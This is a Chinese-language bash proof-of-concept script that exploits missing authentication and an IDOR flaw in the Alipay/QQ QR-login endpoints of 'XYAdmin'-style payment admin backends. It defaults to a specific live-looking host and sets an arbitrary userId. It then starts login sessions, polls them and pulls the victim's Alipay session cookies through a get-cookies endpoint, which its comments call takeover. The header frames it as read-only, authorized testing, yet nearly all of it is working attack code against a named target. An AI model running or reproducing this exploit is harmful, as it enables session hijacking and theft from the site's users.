# XYAdmin 同栈克隆站 · 支付宝/QQ 扫码登录会话管理接口族 免鉴权 + userId 客户端可控
# 定位：broken-access-control / 缺失鉴权 + IDOR（目标标识 userId 未与调用者身份绑定）
# 适用：RuoYi 风格 /prod-api 前端(Vue/Vite) + 第三方扫码登录(支付宝/QQ) 的聚合支付/码商后台及其克隆站
# 只读验证，不要扫爆、不要尝试登录他人支付宝账号；用于授权测试与报告取证

HOST="${1:-https://xcy.jnrc8.com}"
UID_TARGET="${2:-1}"
# 干净出口（示例：mihomo 7890；视环境而定，可用 --noproxy '*' 直连真实目标）
PROXY="${PROXY:-}"

visitorid=$(python3 -c "import secrets;print(secrets.token_hex(16))")   # 32 hex
ts=$(python3 -c "import time;print(int(time.time()*1000))")

req(){ # $1=path
  curl -sk ${PROXY:+-x "$PROXY"} --max-time 20 \
    -H "Visitorid: $visitorid" \
    -H "Scheme: https:" \
    -H "Timestamp: $ts" \
    -H "Referer: $HOST/" \
    -H "Origin: $HOST" \
    -H "User-Agent: Mozilla/5.0" \
    "$HOST$1"; echo
}

echo "== 1) 支付宝 init-login（判免鉴权 + userId 可控）"
req "/prod-api/api/alipay/init-login?userId=$UID_TARGET"
# 期望：{"code":200,"msg":"操作成功","data":{"qrUrl":"https://qr.alipay.com/_d?_b=PAI_LOGIN_DY&securityId=..."}}
# qrUrl 指向 qr.alipay.com 即证明后端真的向支付宝发起了该 userId 的扫码登录会话

echo "== 2) 轮询状态"
req "/prod-api/api/alipay/check-qr-status?userId=$UID_TARGET"
# WAITING=等待扫码；其他值按回显解释（SUCCESS 等）

echo "== 3) 取 Cookie（关键判据）"
req "/prod-api/api/alipay/get-cookies?userId=$UID_TARGET"
# 未登录：{"code":500,"msg":"尚未登录成功"}
# 已登录：{"code":200,"data":{"uid":"<收款支付宝账号>","rsaPublicKey":"<支付宝 Cookie 明文>"}}
#          ← rsaPublicKey 是前端 label="Cookie" 的字段，承载的是 Cookie 本身，不是公钥

echo "== 4) QQ 通道 init-login（该族 QQ 侧更宽松，初始化即回 cookiesCount）"
req "/prod-api/api/qq/init-login?userId=$UID_TARGET"
# 期望：{"code":200,"msg":"初始化成功","data":{"userId","qrId","qrToken","qrUrl":"http://txz.qq.com/p?k=...","loginStatus":"WAITING","cookiesCount":9}}

echo "== 5) 对照组：业务面必须 401（证明是控制器漏鉴权，而非全站鉴权失效）"
req "/prod-api/qrcode/getList?page=1"   # 期望 {"code":401,"msg":"请重新登录"}
req "/prod-api/getInfo"                  # 期望 {"code":401,...}
req "/prod-api/verify"                   # 期望 {"code":401,"msg":"请先登录"}

# ---- 前端契约确认（离线/在线都能做）----
# curl -sk "$HOST/js/alipaylogin.<hash>.js"  → 只含 5 条 GET：
#   /api/alipay/init-login、start-polling、check-qr-status、get-cookies、close-login
# 在 alipay-qrcode chunk 中：
#   he().then(({data:{uid,rsaPublicKey}})=>Cl.value={...Cl.value,uid,rsaPublicKey})
#   且该字段 el-form-item label="Cookie" prop="rsaPublicKey" —— 坐实 rsaPublicKey = Cookie
#
# 判据汇总：
#   init-login 200 + qrUrl=qr.alipay.com        → 免鉴权 + userId 可控 成立
#   get-cookies code=200 且 data.rsaPublicKey 非空 → 已接管该 userId 收款登录态（打到这里才算接管成功）
#   对照三端点全 401                            → 漏洞边界成立（控制器级漏配，非全局）